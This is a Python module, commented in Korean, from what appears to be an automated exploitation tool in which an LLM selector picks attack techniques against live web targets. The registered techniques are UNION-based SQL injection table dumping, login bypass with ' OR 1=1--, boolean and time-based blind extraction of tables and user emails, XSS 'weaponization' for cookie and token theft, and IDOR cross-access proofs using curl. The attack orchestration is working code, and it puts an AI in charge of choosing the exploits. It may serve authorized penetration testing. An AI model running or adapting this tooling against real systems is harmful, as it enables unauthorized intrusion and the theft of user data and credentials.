"""기법 레지스트리 (하이브리드 접근 — 실험).

지금까지 하드코딩/분산돼 있던 '익스플로잇 기법'들을 선언형 레지스트리로 모은다.
각 기법은 {적용 조건, 시도(실측·결정론 검증)}를 갖는다. LLM 선택기(selector)는
'어떤 기법을 어떤 순서로' 고르기만 하고, **성공 판정은 각 기법 내부의 결정론 검증**이
담당한다(환각·오탐 차단). 새 기법 추가 = 레지스트리에 항목 하나.

핵심 불변식: LLM 은 '무엇을 시도할지'만 제안, '성공했는지'는 결정론이 정한다.
"""

from __future__ import annotations

from dataclasses import dataclass, field
from typing import Any, Callable

from ..core.finding import VULN_IDOR, VULN_SQLI, VULN_XSS, Finding
from ..verify.exploit import (
    BlindBooleanExtractor, TimeBlindExtractor, UnionExploitBuilder,
    attach_auth_bypass, detect_db_engine,
)


@dataclass
class TechniqueResult:
    """기법 1회 시도 결과 (결정론 검증 포함)."""

    technique: str
    success: bool
    summary: str = ""
    poc: dict = field(default_factory=dict)   # complete_poc / grounded_exploit 형태


@dataclass
class Technique:
    """하나의 익스플로잇 기법.

    applies(finding) → 이 기법이 적용 가능한 상황인가(결정론 게이트).
    attempt(finding, session, delay) → 실제 타깃에 시도하고 결정론으로 성공 판정.
    """

    name: str
    vuln_type: str
    description: str
    applies: Callable[[Finding], bool]
    attempt: Callable[..., TechniqueResult]


# --- 구체 기법들 (기존 exploit.py 재사용, 성공 판정은 결정론) ------------------

def _is_login(f: Finding) -> bool:
    body = f.location.get("body_template") or {}
    return (f.location.get("kind") == "json_body"
            and any(k.lower() in ("password", "passwd", "pwd", "pass") for k in body))


def _union_applies(f: Finding) -> bool:
    # UNION 추출은 '데이터 반영형'에 쓴다. 로그인류(비번 필드)는 응답이 데이터 미반영 →
    # 인증 우회가 적합하므로 union 기법 대상에서 제외.
    return (f.vuln_type == VULN_SQLI
            and f.location.get("kind", "query") in ("query", "json_body")
            and not _is_login(f))


def _union_attempt(f: Finding, session=None, delay: float = 0.0) -> TechniqueResult:
    from ..detectors.base import InjectionTarget
    loc = f.location
    tgt = InjectionTarget(url=loc.get("url", ""), param=loc.get("param", ""),
                          method=loc.get("method", "GET"),
                          kind=loc.get("kind", "query"),
                          body_template=loc.get("body_template"))
    ex = UnionExploitBuilder(delay=delay).build(session, tgt, detect_db_engine(f))
    if ex.confirmed:
        return TechniqueResult("union_extract", True, ex.summary(),
                               {"type": "union", "context": ex.context,
                                "columns": ex.column_count, "extracted": ex.extracted,
                                "payloads": ex.payloads})
    return TechniqueResult("union_extract", False, "UNION 반영/추출 실패")


def _authbypass_applies(f: Finding) -> bool:
    body = f.location.get("body_template") or {}
    return (f.vuln_type == VULN_SQLI and f.location.get("kind") == "json_body"
            and any(k.lower() in ("password", "passwd", "pwd", "pass") for k in body))


def _authbypass_attempt(f: Finding, session=None, delay: float = 0.0) -> TechniqueResult:
    pl = attach_auth_bypass(f, delay=delay)
    if pl:
        return TechniqueResult("auth_bypass", True, f"인증 우회 성공: {pl!r}",
                               f.evidence.detail.get("complete_poc", {}))
    return TechniqueResult("auth_bypass", False, "인증 우회 실패")


def _uniondump_attempt(f: Finding, session=None, delay: float = 0.0) -> TechniqueResult:
    """체이닝 기법: 테이블 목록 → 민감 테이블의 컬럼 → 표본 행까지 실측."""
    from ..detectors.base import InjectionTarget
    loc = f.location
    tgt = InjectionTarget(url=loc.get("url", ""), param=loc.get("param", ""),
                          method=loc.get("method", "GET"),
                          kind=loc.get("kind", "query"),
                          body_template=loc.get("body_template"))
    res = UnionExploitBuilder(delay=delay).dump_table(session, tgt, detect_db_engine(f))
    if res and res.get("tables"):
        poc = {"type": "union_dump", "tables": res.get("tables"),
               "table": res.get("table"), "columns": res.get("columns"),
               "sampled_column": res.get("sampled_column"), "sample": res.get("sample")}
        return TechniqueResult(
            "union_dump", True,
            f"테이블 '{res.get('table')}' 컬럼·표본행까지 체인 덤프", poc)
    return TechniqueResult("union_dump", False, "체인 추출 실패")


def _blind_applies(f: Finding) -> bool:
    # 블라인드(불리언)는 '응답 반영·에러 노출이 없어도' 통한다 — UNION 의 두 전제가
    # 깨지는 하드닝 타깃용 폴백. 추출기는 쿼리 파라미터만 지원, 로그인류는 제외.
    return (f.vuln_type == VULN_SQLI
            and f.location.get("kind", "query") == "query"
            and not _is_login(f))


def _blind_attempt(f: Finding, session=None, delay: float = 0.0) -> TechniqueResult:
    """블라인드(불리언) 추출: 참/거짓 응답 차이만으로 테이블·표본 값을 한 글자씩 뽑는다.

    UNION 이 실패하는 '에러 숨김·결과 미반영' 타깃에서도 통한다(결정론 성공 판정:
    실제로 글자가 복원돼야 success). SQLite 함수 기준.
    """
    from ..detectors.base import InjectionTarget
    loc = f.location
    tgt = InjectionTarget(url=loc.get("url", ""), param=loc.get("param", ""),
                          method=loc.get("method", "GET"), kind="query")
    bx = BlindBooleanExtractor(delay=delay)
    tables = bx.extract(
        session, tgt,
        "(SELECT group_concat(name) FROM sqlite_master WHERE type='table')")
    if not tables:
        return TechniqueResult("blind_boolean", False, "블라인드 오라클 보정/추출 실패")
    sample = bx.extract(session, tgt, "(SELECT email FROM users LIMIT 1)")
    poc = {"type": "blind", "method": "boolean", "tables": tables,
           "sample_user": sample}
    summ = f"블라인드(불리언)로 테이블 추출: {tables}"
    if sample:
        summ += f" · 표본 users.email={sample}"
    return TechniqueResult("blind_boolean", True, summ, poc)


def _xss_applies(f: Finding) -> bool:
    # XSS 완성형은 '브라우저 실행이 확인된'(reflected-executed) 경우에만. 반영만 된
    # (reflected-parsed) 경우는 실행 미확인 → 완성형 불가로 적용 제외(정직).
    return f.vuln_type == VULN_XSS and f.signal == "reflected-executed"


def _xss_attempt(f: Finding, session=None, delay: float = 0.0) -> TechniqueResult:
    """XSS 무기화: 탐지 단계에서 브라우저 실행이 확인되면(HIT) 탐지기가 이미 완성형
    PoC(browser_url + 쿠키/토큰 탈취 무기화 페이로드)를 Finding 에 담는다. 그 완성형을
    표면화해 SQLi 기법들과 동일한 selector 경로로 통일한다. 실행 미확인이면 실패.
    """
    cp = (f.evidence.detail or {}).get("complete_poc") or {}
    if cp.get("type") == "xss" and cp.get("weaponized"):
        return TechniqueResult(
            "xss_weaponize", True,
            f"브라우저 실행 확인(HIT) → 무기화 페이로드 제시: {cp.get('browser_url','')}", cp)
    return TechniqueResult("xss_weaponize", False, "브라우저 실행 미확인 — 완성형 불가")


def _blind_time_attempt_factory(db_engine: str, sleep_s: float):
    def _attempt(f: Finding, session=None, delay: float = 0.0) -> TechniqueResult:
        """시간 기반 블라인드(opt-in 최후 폴백): 응답차·에러·불리언차 모두 없을 때
        '참이면 지연'을 오라클로 값 추출. 느리고 지터 민감 → 명시 opt-in 일 때만."""
        from ..detectors.base import InjectionTarget
        loc = f.location
        tgt = InjectionTarget(url=loc.get("url", ""), param=loc.get("param", ""),
                              method=loc.get("method", "GET"), kind="query")
        eng = db_engine or detect_db_engine(f) or "MySQL"
        bx = TimeBlindExtractor(delay=delay, db_engine=eng, sleep_s=sleep_s)
        tables = bx.extract(
            session, tgt,
            "(SELECT group_concat(name) FROM sqlite_master WHERE type='table')")
        if not tables:
            return TechniqueResult("blind_time", False, "시간 오라클 보정/추출 실패")
        return TechniqueResult("blind_time", True,
                               f"시간 기반 블라인드로 추출: {tables}",
                               {"type": "blind", "method": "time", "engine": eng,
                                "tables": tables})
    return _attempt


def _idor_applies(f: Finding) -> bool:
    return f.vuln_type == VULN_IDOR


def _idor_attempt(f: Finding, session=None, delay: float = 0.0) -> TechniqueResult:
    """IDOR 완성형: 교차 접근(A 자격으로 B 객체 획득)은 탐지 단계에서 이미 재현된다.
    탐지기가 담아둔 완성형 PoC(공격자 자격 curl + 피해자 데이터 반환)를 표면화한다.
    """
    cp = (f.evidence.detail or {}).get("complete_poc") or {}
    if cp.get("type") == "idor" and cp.get("curl"):
        return TechniqueResult(
            "idor_access", True, f"교차 접근 완성형: {cp.get('note','')[:90]}", cp)
    return TechniqueResult("idor_access", False, "교차 접근 완성형 PoC 없음")


DEFAULT_TECHNIQUES: list[Technique] = [
    Technique("union_dump", VULN_SQLI,
              "UNION 체이닝: 테이블→민감 테이블의 컬럼→표본 행까지 단계적으로 추출",
              _union_applies, _uniondump_attempt),
    Technique("auth_bypass", VULN_SQLI,
              "로그인류 SQLi: 자격증명 필드에 ' OR 1=1-- 주입해 인증 우회(토큰 발급)",
              _authbypass_applies, _authbypass_attempt),
    Technique("union_extract", VULN_SQLI,
              "UNION SELECT 로 컬럼 수 맞춰 시스템 테이블/데이터 추출(응답 반영 필요)",
              _union_applies, _union_attempt),
    Technique("blind_boolean", VULN_SQLI,
              "블라인드(불리언): 참/거짓 응답 차이만으로 값 추출 — 에러 숨김·결과 "
              "미반영 타깃에서도 통하는 폴백(UNION 실패 시)",
              _blind_applies, _blind_attempt),
    Technique("xss_weaponize", VULN_XSS,
              "XSS 무기화: 브라우저 실행 확인 시 쿠키/토큰 탈취 완성형 페이로드 제시",
              _xss_applies, _xss_attempt),
    Technique("idor_access", VULN_IDOR,
              "IDOR 완성형: 공격자 자격으로 피해자 객체 교차 접근 재현(PoC curl)",
              _idor_applies, _idor_attempt),
]


class TechniqueRegistry:
    def __init__(self, techniques: list[Technique] | None = None,
                 include_time_blind: bool = False, db_engine: str = "MySQL",
                 time_sleep_s: float = 2.0) -> None:
        """include_time_blind: 시간 기반 블라인드를 **최후 폴백**으로 추가(opt-in).
        느리고 지터에 민감하며 연약 타깃에 부하를 주므로 기본은 꺼둔다. SQLite 는
        sleep 미지원이라 실효가 낮음 — MySQL/PostgreSQL 대상에서만 권장."""
        self.techniques = list(techniques if techniques is not None else DEFAULT_TECHNIQUES)
        if include_time_blind:
            self.techniques.append(Technique(
                "blind_time", VULN_SQLI,
                "시간 기반 블라인드(opt-in): 응답차·에러·불리언차 모두 없을 때 '참이면 "
                "지연'을 오라클로 값 추출 — 느린 최후 폴백",
                _blind_applies, _blind_time_attempt_factory(db_engine, time_sleep_s)))

    def register(self, t: Technique) -> None:
        self.techniques.append(t)

    def applicable(self, finding: Finding) -> list[Technique]:
        """적용 가능한 기법만(결정론 게이트)."""
        return [t for t in self.techniques if t.applies(finding)]

    def by_name(self, name: str) -> Technique | None:
        return next((t for t in self.techniques if t.name == name), None)
